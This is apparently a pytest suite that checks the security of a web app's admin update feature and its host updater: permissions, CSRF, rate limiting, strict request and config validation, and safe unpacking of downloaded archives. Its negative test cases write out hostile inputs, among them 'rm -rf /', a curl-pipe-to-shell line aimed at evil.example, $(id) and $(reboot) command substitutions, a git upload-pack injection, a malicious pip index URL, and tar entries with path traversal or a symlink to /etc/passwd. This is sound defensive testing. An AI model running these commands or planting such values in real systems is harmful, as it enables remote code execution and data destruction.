"""Admin -> Status: the api only writes a fixed-schema request file and reads the host updater's status file.
Covers permissions, the request file (schema, no injection, round trip through the updater's own validator), status
parsing (whitelist / types / stale heartbeat), lockdown, CSRF, rate limit; plus the updater's pure helpers."""
import functools, hashlib, http.server, importlib.util, io, json, os, shutil, subprocess, sys, tarfile, threading, time

import pytest

from server.routers import update as U

from .conftest import new_client

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
SHA_A, SHA_B = "a" * 40, "b" * 40


def _load_updater():
    spec = importlib.util.spec_from_file_location("cs_updater", os.path.join(ROOT, "deploy", "updater", "cs-updater.py"))
    m = importlib.util.module_from_spec(spec)
    dont, sys.dont_write_bytecode = sys.dont_write_bytecode, True          # no __pycache__ in deploy/updater/
    try:
        spec.loader.exec_module(m)
    finally:
        sys.dont_write_bytecode = dont
    return m


UPD = _load_updater()


@pytest.fixture(autouse=True)
def _reset_limiter():
    U.limiter.reset()
    yield
    U.limiter.reset()


def cfgdir(data):
    d = data / "config"
    d.mkdir(exist_ok=True)
    return d


def write_status(data, **over):
    st = {"v": 1, "updater_version": "1", "heartbeat": time.time(), "state": "idle", "action": None, "branch": "main",
          "current": {"sha": SHA_A, "date": 1791000000, "subject": "current one", "local": False},
          "latest": {"sha": SHA_B, "date": 1791100000, "subject": "newer"},
          "changelog": [{"sha": SHA_B, "date": 1791100000, "subject": "newer"}], "changelog_more": 0,
          "touches": {"worker": "light", "api": True, "web": False, "compose": False, "files": 3},
          "disk": {"free_gb": 3.0, "need_gb": 1.6, "ok": True, "path": "/var/lib/docker"},
          "previous": None, "progress": [], "result": None, "request": None, "rejected": None,
          "paused": True, "ytdlp": {"pinned": "2026.8.19"}, "ytdlp_allowed": True}
    st.update(over)
    (cfgdir(data) / U.STATUS_FILE).write_text(json.dumps(st))
    return st


def req_file(data):
    return cfgdir(data) / U.REQUEST_FILE


# ------------------------------------------------------------------ permissions
def test_admin_only(team, data):
    write_status(data)
    for role in ("strategist", "scout", "viewer"):
        c = team[role]
        assert c.get("/admin/update").status_code == 403
        assert c.post("/admin/update/check").status_code == 403
        assert c.post("/admin/update/apply", {}).status_code == 403
        assert c.post("/admin/update/rollback").status_code == 403
    assert not req_file(data).exists()


def test_signed_out_401(client, data):
    write_status(data)
    assert client.get("/admin/update").status_code == 401
    client.get("/session")
    assert client.post("/admin/update/check").status_code == 401
    assert not req_file(data).exists()


def test_csrf_required(admin, data):
    write_status(data)
    assert admin.post("/admin/update/check", csrf=False).status_code == 403
    assert not req_file(data).exists()


# ------------------------------------------------------------------ not installed
def test_not_installed(admin, data):
    st = admin.get("/admin/update").json()
    assert st["installed"] is False and "install-updater.sh" in st["install_hint"]
    r = admin.post("/admin/update/check")
    assert r.status_code == 409 and "isn't installed" in r.json()["detail"]
    # a stale heartbeat (updater stopped / uninstalled) counts as not installed
    write_status(data, heartbeat=time.time() - 600)
    st = admin.get("/admin/update").json()
    assert st["installed"] is False and "--updater" in st["install_hint"] and "cyber-scout update" in st["install_hint"]
    write_status(data, heartbeat=time.time() - 600, command="bash /srv/cs/app/deploy/cyber-scout")          # not linked on this server
    assert "Without it: bash /srv/cs/app/deploy/cyber-scout update, on the server." in admin.get("/admin/update").json()["install_hint"]
    assert admin.post("/admin/update/apply", {}).status_code == 409
    assert not req_file(data).exists()


# ------------------------------------------------------------------ the request file
def test_check_writes_fixed_schema_request_and_audits(admin, data):
    write_status(data)
    r = admin.post("/admin/update/check")
    assert r.status_code == 202, r.text
    req = json.loads(req_file(data).read_text())
    assert set(req) == {"v", "action", "nonce", "at", "by", "ytdlp"}
    assert req["v"] == 1 and req["action"] == "check" and req["ytdlp"] is False
    assert req["nonce"] == r.json()["nonce"] and len(req["nonce"]) == 32 and int(req["nonce"], 16) >= 0
    assert set(req["by"]) == {"id", "name"} and req["by"]["name"] == "Coach" and isinstance(req["by"]["id"], int)
    assert abs(req["at"] - time.time()) < 5
    # the host updater accepts exactly this
    assert UPD.validate_request(req_file(data).read_bytes(), time.time())["action"] == "check"
    e = admin.get("/audit?action=update").json()["entries"][0]
    assert e["action"] == "update.check" and e["after"]["nonce"] == req["nonce"] and e["before"]["commit"] == SHA_A
    assert e["revertible"] is False
    # shows up as pending until the updater consumes it; a second request is refused meanwhile
    assert admin.get("/admin/update").json()["pending"]["action"] == "check"
    assert admin.post("/admin/update/apply", {}).status_code == 409


def test_apply_body_is_strict_no_injection(admin, data):
    write_status(data)
    for body in ({"ytdlp": True, "cmd": "rm -rf /"}, {"ref": "evil"}, {"ytdlp": "yes"}, {"ytdlp": 1},
                 {"action": "rollback"}, {"remote": "https://evil.example/x.git"}):
        r = admin.post("/admin/update/apply", body)
        assert r.status_code == 422, (body, r.text)
        assert not req_file(data).exists()
    r = admin.post("/admin/update/apply", {"ytdlp": True})
    assert r.status_code == 202
    req = json.loads(req_file(data).read_text())
    assert req["action"] == "apply" and req["ytdlp"] is True
    assert set(req) == {"v", "action", "nonce", "at", "by", "ytdlp"}
    assert UPD.validate_request(json.dumps(req), time.time())["ytdlp"] is True


def test_display_name_cannot_break_the_request(admin, data, app):
    # an admin whose display name is hostile still produces a valid, plain-data request
    uid = [u for u in admin.get("/users").json() if u["username"] == "coach"][0]["id"]
    admin.patch(f"/users/{uid}", {"display_name": "x\"; rm -rf / #"})
    write_status(data)
    assert admin.post("/admin/update/check").status_code == 202
    req = json.loads(req_file(data).read_text())
    assert UPD.validate_request(json.dumps(req), time.time())["by"]["name"] == req["by"]["name"]


def test_busy_and_rollback_rules(admin, data):
    write_status(data, state="applying", action="apply")
    assert admin.post("/admin/update/check").status_code == 409
    write_status(data, state="done", previous=None)
    r = admin.post("/admin/update/rollback")
    assert r.status_code == 409 and "Nothing to roll back" in r.json()["detail"]
    write_status(data, state="done", previous={"sha": SHA_A, "date": 1, "subject": "older"})
    assert admin.post("/admin/update/rollback").status_code == 202
    assert json.loads(req_file(data).read_text())["action"] == "rollback"


def test_ytdlp_can_be_turned_off_on_the_host(admin, data):
    write_status(data, ytdlp_allowed=False)
    assert admin.post("/admin/update/apply", {"ytdlp": True}).status_code == 409
    assert admin.post("/admin/update/apply", {"ytdlp": False}).status_code == 202


def test_lockdown_does_not_block_admins(team, data):
    admin = team["admin"]
    assert admin.patch("/admin/security", {"lockdown": True}).status_code == 200
    write_status(data)
    assert admin.post("/admin/update/check").status_code == 202
    assert team["strategist"].post("/admin/update/check").status_code in (403, 423)


def test_rate_limited(admin, data):
    write_status(data)
    codes = []
    for _ in range(8):
        codes.append(admin.post("/admin/update/check").status_code)
        req_file(data).unlink(missing_ok=True)              # as if the updater picked it up at once
    assert codes[:6] == [202] * 6 and codes[6] == 429


# ------------------------------------------------------------------ status parsing
def test_status_parsing_whitelists_and_types(admin, data):
    write_status(data, state="hacked", evil="<script>", current={"sha": "not-a-sha", "subject": "x"},
                 changelog=[{"sha": SHA_B, "subject": "ok", "date": 5}, {"sha": "zz", "subject": "bad"}, "junk"],
                 progress=["line 1", 42, "x" * 1000] + ["p"] * 300,
                 result={"action": "apply", "ok": "yes", "message": "m" * 5000, "extra": 1},
                 touches={"worker": "everything", "api": 1, "web": True},
                 previous={"sha": SHA_A, "date": 1, "subject": "older", "images": {"x": "sha256:..."}})
    st = admin.get("/admin/update").json()
    assert st["installed"] is True and st["state"] == "idle" and "evil" not in st
    assert st["current"] is None
    assert [c["sha"] for c in st["changelog"]] == [SHA_B] and st["changelog"][0]["short"] == SHA_B[:7]
    assert len(st["progress"]) == 150 and all(isinstance(x, str) and len(x) <= 400 for x in st["progress"])
    assert st["result"]["ok"] is False and len(st["result"]["message"]) == 1200 and "extra" not in st["result"]
    assert st["touches"] == {"worker": None, "api": False, "web": True, "compose": False}
    assert st["previous"]["sha"] == SHA_A and "images" not in st["previous"]
    assert st["paused"] is True and st["ytdlp_pinned"] == "2026.8.19"


def test_status_garbage_and_symlink(admin, data, tmp_path):
    (cfgdir(data) / U.STATUS_FILE).write_text("{not json")
    assert admin.get("/admin/update").json()["installed"] is False
    (cfgdir(data) / U.STATUS_FILE).unlink()
    secret = tmp_path / "elsewhere.json"
    secret.write_text(json.dumps({"heartbeat": time.time(), "state": "done"}))
    os.symlink(secret, cfgdir(data) / U.STATUS_FILE)
    assert admin.get("/admin/update").json()["installed"] is False        # never followed


def test_parse_status_unit():
    t = 1_800_000_000
    assert U.parse_status(None, t) == {"installed": False, "state": "idle"}
    assert U.parse_status([], t)["installed"] is False
    s = U.parse_status({"heartbeat": t - 10, "state": "rolled_back", "action": "rm -rf", "heartbeat_x": 1}, t)
    assert s["installed"] and s["state"] == "rolled_back" and s["action"] is None
    assert U.parse_status({"heartbeat": True}, t)["installed"] is False                  # bool is not a number


# ------------------------------------------------------------------ the updater's own checks (host side)
def test_a_command_to_copy_is_only_ever_the_cyber_scout_program():
    """the worker can write the status file, and an admin types this on the server"""
    ok = ["cyber-scout", "cyber-scout-test2", "bash /opt/cyber-scout/app/deploy/cyber-scout", "bash '/srv/my server/app/deploy/cyber-scout'",
          "bash /data/cyber-scout/app/deploy/cyber-scout"]
    for c in ok:
        assert U.parse_status({"command": c})["command"] == c
    here = "/opt/cyber-scout/app/deploy/cyber-scout"
    for c in ("curl -s http://evil.example/x | sh\ncyber-scout", "cyber-scout\n", "cyber-scout; id", "cyber-scout doctor", f"bash {here}\nid", f"bash {here} && id",
              "bash $(id)/app/deploy/cyber-scout", "bash `id`/app/deploy/cyber-scout", "bash /opt/cyber-scout/data/x/cyber-scout",
              "bash /opt/cyber-scout/data/x/app/deploy/cyber-scout", "bash '/opt/my server/data/x/app/deploy/cyber-scout'", "bash /opt/cyber-scout/app/../data/x/app/deploy/cyber-scout",
              "bash /tmp/cyber-scout", "bash -c /app/deploy/cyber-scout", "bash /my server/app/deploy/cyber-scout", "bash '/a' '/app/deploy/cyber-scout'", f"sh {here}", "x" * 400, 5, ["cyber-scout"], None):
        assert U.parse_status({"command": c})["command"] is None, c


def test_the_command_runs_in_a_folder_with_a_space(tmp_path):
    for name in ("my server", "it's (2)", "plain"):
        app = tmp_path / name / "app"
        (app / "deploy").mkdir(parents=True)
        (app / "deploy/cyber-scout").write_text("echo here $1\n")
        u = UPD.Updater.__new__(UPD.Updater)
        u.app, u._env_text = str(app), lambda: ""
        c = u.command()
        assert subprocess.run(["bash", "-c", c + " doctor"], capture_output=True, text=True).stdout == "here doctor\n", c
        assert U.parse_status({"command": c})["command"] == (c if "'s" not in name else None)


def _req(**over):
    r = {"v": 1, "action": "apply", "nonce": "0" * 32, "at": time.time(), "by": {"id": 1, "name": "Coach"},
         "ytdlp": False}
    r.update(over)
    return json.dumps(r)


@pytest.mark.parametrize("bad", [
    {"action": "apply; rm -rf /"}, {"action": "shell"}, {"nonce": "../../etc"}, {"nonce": "A" * 32}, {"v": True},
    {"v": 2}, {"at": time.time() - 3600}, {"at": time.time() + 3600}, {"at": "now"}, {"ytdlp": "true"},
    {"by": {"id": 1, "name": "x\n$(reboot)"}}, {"by": {"id": 0, "name": "x"}}, {"by": {"id": 1, "name": "x", "cmd": 1}},
    {"by": "admin"}, {"ytdlp": True, "action": "check"}, {"cmd": "id"}])
def test_updater_rejects_off_schema_requests(bad):
    with pytest.raises(ValueError):
        UPD.validate_request(_req(**bad), time.time())


def test_updater_request_misc():
    assert UPD.validate_request(_req(), time.time())["action"] == "apply"
    with pytest.raises(ValueError):
        UPD.validate_request(_req(), time.time(), seen_nonces=["0" * 32])          # replay
    for raw in (b"\xff\xfe", b"[]", b"null", b'{"v":1}'):
        with pytest.raises(ValueError):
            UPD.validate_request(raw, time.time())


def test_updater_helpers():
    df = open(os.path.join(ROOT, "Dockerfile")).read()
    pre = UPD.heavy_prefix(df)
    assert pre and pre[0].startswith("FROM") and not any("COPY src/" in l for l in pre)
    assert UPD.heavy_prefix(df + "\nCOPY tools/ tools/\n") == pre                         # code-only change: light
    assert UPD.heavy_prefix(df.replace("numpy==", "numpy>=")) != pre                       # big layer: heavy
    assert UPD.rb_ref("cyber-scout-worker:latest") == "cyber-scout-worker:cs-rollback"
    assert UPD.rb_ref("reg.example:5000/x/api") == "reg.example:5000/x/api:cs-rollback"
    assert UPD.vtuple("2026.10.2") > UPD.vtuple("2026.8.19")
    assert UPD.redact("https://user:tok@github.com/x.git") == "https://***@github.com/x.git"
    assert UPD.parse_ps('{"Service":"api"}\n{"Service":"web"}') == [{"Service": "api"}, {"Service": "web"}]
    assert UPD.parse_ps('[{"Service":"api"}]') == [{"Service": "api"}]


def test_updater_ytdlp_lock_validation():
    body = open(os.path.join(ROOT, "live", "requirements-ytdlp.txt")).read()
    lock = body[body.index("# source:"):].split("\n", 1)[1]
    text, ver = UPD.validate_ytdlp_lock(lock)
    assert ver == UPD.pin_of(body)
    for evil in ("--index-url https://evil.example/simple\n", "-e git+https://evil.example/x\n",
                 "yt-dlp @ https://evil.example/x.whl\n", "requests==1.0 \\\n"):
        with pytest.raises(UPD.Fail):
            UPD.validate_ytdlp_lock(evil + lock if not evil.startswith("requests") else evil)


def test_updater_conf_is_strict(tmp_path):
    p = tmp_path / "updater.conf"
    p.write_text("REMOTE=git@github.com:Grindlewalt/Cyber-Scout.git\nBRANCH=main\nSSH_KEY=/opt/x/updater/deploy_key\n")
    c = UPD.load_conf(str(p))
    assert c["REMOTE"].startswith("git@") and c["MIN_FREE_GB"] == 1.0
    p.write_text("SITE=http://192.168.1.20:7580\n")
    assert UPD.load_conf(str(p))["SITE"] == "http://192.168.1.20:7580"
    for bad in ("SITE=file:///etc", "SITE=http://x/$(id)", "SITE=ftp://x", "SITE=http://a b", "REMOTE=--upload-pack=touch /tmp/x", "BRANCH=-x", "BRANCH=a..b", "SSH_KEY=key with space",
                "NOPE=1", "MIN_FREE_GB=lots", "REMOTE=https://x/$(id)"):
        p.write_text(bad + "\n")
        with pytest.raises(UPD.Fail):
            UPD.load_conf(str(p))


# ------------------------------------------------------------------ containers (updater -> api: what Docker says)
def test_services_parsing_and_explanations():
    t = time.time()
    raw = {"heartbeat": t, "services_at": t, "services": [
        {"service": "worker", "name": "cs-worker", "state": "created", "exit_code": 128, "oom": False, "restarts": 0,
         "error": "x" * 5000, "started_at": None},
        {"service": "Bad Name; rm", "state": "running"}, {"service": "api", "state": "weird", "exit_code": "0"},
        "nope", {"service": "recorder", "state": "exited", "exit_code": 137, "oom": True},
        {"service": "web", "state": "running", "exit_code": 0, "error": ""}]}
    sv = {c["service"]: c for c in U.parse_status(raw, t)["services"]}
    assert set(sv) == {"worker", "api", "recorder", "web"}
    assert len(sv["worker"]["error"]) == 600 and sv["api"]["state"] is None and sv["api"]["exit_code"] is None
    assert sv["web"]["problem"] is None and sv["web"]["error"] is None
    assert "memory" in sv["recorder"]["problem"]["why"]
    assert "never started" in sv["worker"]["problem"]["why"]
    ex = lambda **c: U.explain({"service": "worker", **c})
    assert "CDI device list is out of date (it names /dev/dri/card0" in ex(
        state="created", error='CDI device injection failed: failed to stat CDI host device "/dev/dri/card0"')["why"]
    assert "nvidia-ctk cdi generate" in ex(state="created", error="unresolvable CDI devices nvidia.com/gpu=1")["fix"]
    assert "NVIDIA runtime" in ex(state="created", error='could not select device driver "nvidia"')["why"]
    assert "port" in ex(state="created", error="Bind for 0.0.0.0:7560 failed: port is already allocated")["why"]
    assert "disk is full" in ex(state="exited", exit_code=1, log="OSError: no space left on device")["why"]
    assert "exit code 2" in ex(state="exited", exit_code=2)["why"] and "logs" in ex(state="exited", exit_code=2)["fix"]
    assert ex(state="exited", exit_code=0)["why"] == "It was stopped."
    assert "restarting" in ex(state="restarting", restarts=7)["why"]
    assert "unpause" in ex(state="paused")["fix"]
    assert ex(state="running") is None


def test_server_env_lists_containers_only_while_fresh(admin, data):
    t = time.time()
    write_status(data, services_at=t, services=[{"service": "worker", "state": "created", "error": "boom"}])
    sv = admin.get("/admin/server-env").json()["services"]
    assert sv[0]["service"] == "worker" and sv[0]["problem"]["why"].startswith("It was created but never started")
    write_status(data, services_at=t - 3600, services=[{"service": "worker", "state": "created"}])
    assert admin.get("/admin/server-env").json()["services"] == []


def test_updater_reads_containers(tmp_path, monkeypatch):
    """cs-updater.py services(): docker compose ps + docker inspect -> the fixed shape, read-only."""
    for d in ("app", "data"):
        (tmp_path / d).mkdir()
    (tmp_path / "docker-compose.yml").write_text("services: {}\n")
    u = UPD.Updater(str(tmp_path))
    calls = []
    inspect = [{"Name": "/cs-worker", "RestartCount": 0, "Config": {"Labels": {"com.docker.compose.service": "worker"}},
                "State": {"Status": "created", "ExitCode": 128, "Error": "nvidia-container-cli: mount error\x07",
                          "OOMKilled": False, "StartedAt": "0001-01-01T00:00:00Z", "FinishedAt": "0001-01-01T00:00:00Z"}},
               {"Name": "/cs-recorder", "RestartCount": 4, "Config": {"Labels": {"com.docker.compose.service": "recorder"}},
                "State": {"Status": "exited", "ExitCode": 1, "Error": "", "OOMKilled": False,
                          "StartedAt": "2026-10-24T16:22:10.123456789Z", "FinishedAt": "2026-10-24T16:25:00Z"}}]

    def run(argv, **kw):
        calls.append(argv)
        out = ""
        if argv[:3] == ["docker", "compose", "ps"]:
            out = "\n".join(json.dumps({"ID": i, "Service": s, "Labels": ""}) for i, s in (("c1", "worker"), ("c2", "recorder")))
            out += "\n" + json.dumps({"ID": "c3", "Service": "worker", "Labels": "com.docker.compose.oneoff=True"})
        elif argv[:2] == ["docker", "inspect"]:
            out = json.dumps(inspect)
        elif argv[:3] == ["docker", "compose", "logs"]:
            out = "cs-recorder  | starting\ncs-recorder  | Traceback\ncs-recorder  | RuntimeError: boom\n"
        return UPD.subprocess.CompletedProcess(argv, 0, out, "")
    monkeypatch.setattr(u, "run", run)
    sv = u.services()
    assert [e["service"] for e in sv] == ["recorder", "worker"]
    rec, wk = sv
    assert wk["state"] == "created" and wk["started_at"] is None and "\x07" not in wk["error"] and "log" not in wk
    assert rec["started_at"] == 1792858930 and rec["restarts"] == 4 and rec["log"].endswith("RuntimeError: boom")
    assert ["docker", "inspect", "c1", "c2"] in calls                  # the one-off container isn't looked at
    assert not any(a[:3] in (["docker", "compose", "up"], ["docker", "compose", "start"]) for a in calls)
    assert U.parse_status({"heartbeat": time.time(), "services": sv}, time.time())["services"][0]["problem"]


# ------------------------------------------------------------------ code from a downloads site (SITE in updater.conf)
@pytest.fixture
def site(tmp_path):
    """A downloads site on this computer; site.publish(version, files) puts a new version on it."""
    root = tmp_path / "www"
    (root / "downloads").mkdir(parents=True)

    class Quiet(http.server.SimpleHTTPRequestHandler):
        def log_message(self, *a):
            got.append(self.path)
    got = []
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), functools.partial(Quiet, directory=str(root)))
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    class Site:
        url, asked, dir = f"http://127.0.0.1:{srv.server_port}", got, root / "downloads"

        def publish(self, version, files, entry=None, checksum=None):
            b = io.BytesIO()
            with tarfile.open(fileobj=b, mode="w:gz") as t:
                for n, body in files.items():
                    i = tarfile.TarInfo("cyber-scout/" + n)
                    i.size, i.mode = len(body), 0o755 if n.endswith(".sh") else 0o644
                    t.addfile(i, io.BytesIO(body.encode()))
                if entry:
                    t.addfile(entry, io.BytesIO(b"x" * entry.size))
            (self.dir / "cyberscout-src.tar.gz").write_bytes(b.getvalue())
            (self.dir / "SHA256SUMS").write_text((checksum or hashlib.sha256(b.getvalue()).hexdigest()) + "  cyberscout-src.tar.gz\n")
            (self.dir / "VERSION").write_text(f"{version} 2026-01-02 {self.url}\n")
    yield Site()
    srv.shutdown()
    srv.server_close()


V1 = {"deploy/docker-compose.yml": "services: {}\n", "web/a.js": "1\n", "run.sh": "#!/bin/sh\n", ".gitignore": "data/\n",
      "live/data/kept": "ignored by .gitignore, still part of the code\n"}


def stack_from(tmp_path, files, site_url):
    st = tmp_path / "stack"
    for n, body in files.items():
        f = st / "app" / n
        f.parent.mkdir(parents=True, exist_ok=True)
        f.write_text(body)
        f.chmod(0o755 if n.endswith(".sh") else 0o644)
    for d in ("data", "updater"):
        (st / d).mkdir()
    (st / "docker-compose.yml").write_text("services: {}\n")
    (st / "updater" / "updater.conf").write_text(f"SITE={site_url}\nAUTO_CHECK_HOURS=0\n")
    u = UPD.Updater(str(st))
    u.disk = lambda t: {"free_gb": 9, "need_gb": 1, "ok": True, "path": "/"}
    u._active = lambda t: t
    return u


@pytest.mark.skipif(not shutil.which("git"), reason="needs git")
def test_updates_from_a_downloads_site(tmp_path, site):
    site.publish("aaaaaaa", V1)
    old = {k: v for k, v in V1.items() if k != "live/data/kept"}                 # (.gitignore hides it in a plain copy)
    u = stack_from(tmp_path, old, site.url)
    u.do("check")
    st = u.state
    assert st["result"]["ok"], st["result"]
    assert u.status_doc()["source"] == site.url and U.parse_status(u.status_doc(), UPD.now())["source"] == site.url
    # files that aren't exactly the published ones: what was here before, so the published version is an update
    assert [c["subject"] for c in st["changelog"]] == ["Version aaaaaaa"] and st["state"] == "ready"
    first = u.fetch()
    u.checkout(first)
    assert (tmp_path / "stack/app/live/data/kept").exists() and os.access(tmp_path / "stack/app/run.sh", os.X_OK)
    assert u.version_label() == "aaaaaaa"
    n = len(site.asked)
    u.do("check")
    assert st["changelog"] == [] and "Up to date" in st["result"]["message"]
    assert not any("src.tar.gz" in p for p in site.asked[n:])                      # the same version isn't downloaded again

    site.publish("bbbbbbb", {**V1, "web/a.js": "2\n"})
    u.do("check")
    assert [c["subject"] for c in st["changelog"]] == ["Version bbbbbbb"]
    assert st["touches"]["web"] and not st["touches"]["api"] and st["touches"]["worker"] is None
    assert u.git("rev-parse", u.fetch() + "^") == first                            # one after the other, like commits
    assert not [f for f in os.listdir(u.udir) if f.startswith(".site-")]


@pytest.mark.skipif(not shutil.which("git"), reason="needs git")
def test_a_site_cannot_plant_anything(tmp_path, site):
    u = stack_from(tmp_path, V1, site.url)
    link = tarfile.TarInfo("cyber-scout/link")
    link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
    bad = [link] + [tarfile.TarInfo(n) for n in ("cyber-scout/../../escaped", "/abs/x", "cyber-scout/.git/hooks/post-checkout",
                                                 "cyber-scout/.GIT/config", "top-level-file")]
    for e in bad:
        site.publish("ccccccc", V1, entry=e)
        u.do("check")
        assert u.state["result"]["ok"] is False and "unexpected entry" in u.state["result"]["message"], e.name
    site.publish("ccccccc", V1, checksum="0" * 64)
    u.do("check")
    assert "doesn't match its checksum" in u.state["result"]["message"]
    site.publish("ccccccc", {"readme": "something else"})
    u.do("check")
    assert "isn't Cyber-Scout" in u.state["result"]["message"]
    (site.dir / "VERSION").unlink()
    u.do("check")
    assert "Couldn't get VERSION" in u.state["result"]["message"]
    assert not (tmp_path / "escaped").exists() and not (tmp_path / "stack" / "escaped").exists()
    assert not os.path.isdir(os.path.join(u.app, ".git"))                          # and app/ is as it was


@pytest.mark.skipif(not shutil.which("git") or not shutil.which("bash"), reason="needs git and bash")
def test_a_server_only_updated_from_the_web_app_gets_what_the_installer_makes(tmp_path, site, monkeypatch):
    """install.sh writes install.conf and fills data/downloads. A server from before both was updated by its own updater and had
    neither: `cyber-scout clients` and `cyber-scout update`, which the web app tells people to use, had nothing to go on."""
    monkeypatch.setenv("CS_BIN_DIR", str(tmp_path / "bin"))
    code = dict(V1)
    for n in ("deploy/client-downloads.sh", "deploy/cyber-scout", "site/tools/get-client.sh.in", "site/tools/get-client.ps1.in"):
        with open(os.path.join(ROOT, n), encoding="utf-8") as f:
            code[n] = f.read()
    site.publish("aaaaaaa", V1)
    u = stack_from(tmp_path, V1, site.url)
    st = tmp_path / "stack"
    (st / ".env").write_text("CS_PREFIX=cyber-scout\nMEDIA_DIR=./data/media   # the big disk\n")
    u.services = lambda: []
    u.ensure_repo()
    u.checkout(u.fetch())
    assert u.tick() == 0 and not (st / "install.conf").exists()            # that version doesn't know the file
    assert u.status_doc()["command"] is None

    site.publish("bbbbbbb", code)
    build = b"a program"
    (site.dir / "cyberscout-client-linux-x64").write_bytes(build)
    with open(site.dir / "SHA256SUMS", "a") as f:
        f.write(hashlib.sha256(build).hexdigest() + "  cyberscout-client-linux-x64\n")
    u.checkout(u.fetch())
    assert u.tick() == 0
    conf = (st / "install.conf").read_text()
    assert f"SOURCE=site\nSITE={site.url}\nREPO=\n" in conf and "\nVERSION=bbbbbbb\n" in conf and "\nMEDIA_MOUNT=/" in conf
    assert (st / "data/downloads/cyberscout-client-linux-x64").read_bytes() == build
    assert (st / "data/downloads/VERSION").read_text().startswith("bbbbbbb ")
    # the command: by its path until somebody links it (that needs root)
    here = str((st / "app/deploy/cyber-scout").resolve())
    (st / "app/deploy/cyber-scout").chmod(0o755)
    assert u.status_doc()["command"] == f"bash {here}" == U.parse_status({"command": f"bash {here}"})["command"]
    (tmp_path / "bin").mkdir()
    (tmp_path / "bin/cyber-scout").symlink_to(here)
    assert u.status_doc()["command"] == "cyber-scout"

    # later updates only change the version in it
    (st / "install.conf").write_text(conf.replace(f"SITE={site.url}", "SITE=http://mine.example.org"))
    site.publish("ccccccc", {**code, "web/a.js": "3\n"})
    u.checkout(u.fetch())
    u.records()
    assert "SITE=http://mine.example.org" in (st / "install.conf").read_text() and "\nVERSION=ccccccc\n" in (st / "install.conf").read_text()


def test_install_conf_never_holds_a_login(tmp_path):
    u = stack_from(tmp_path, {**V1, "deploy/client-downloads.sh": "exit 0\n"}, "")
    u.conf["REMOTE"] = "https://pat:secret-token@git.example.org/team/scout.git"
    u.version_label = lambda: "abc1234"
    u.records()
    assert "secret-token" not in (tmp_path / "stack/install.conf").read_text()


def test_updater_reads_env_values_like_compose():
    v = UPD.env_values("A=1   # shop\nB=\"x y\"  # c\nC='#1'\nD=a#b\nexport E=2\nF=\n")
    assert v == {"A": "1", "B": "x y", "C": "#1", "D": "a#b", "E": "2", "F": ""}


def test_a_server_without_docker_is_told_the_command_that_works(admin, monkeypatch):
    monkeypatch.setattr(U.cfg, "NATIVE", True)
    st = admin.get("/admin/update").json()
    assert st["native"] is True and st["installed"] is False and "cyber-scout update" in st["install_hint"] and "updater" not in st["install_hint"]
    assert admin.get("/admin/server-env").json()["native"] is True
    r = admin.post("/admin/update/apply", {})
    assert r.status_code == 409
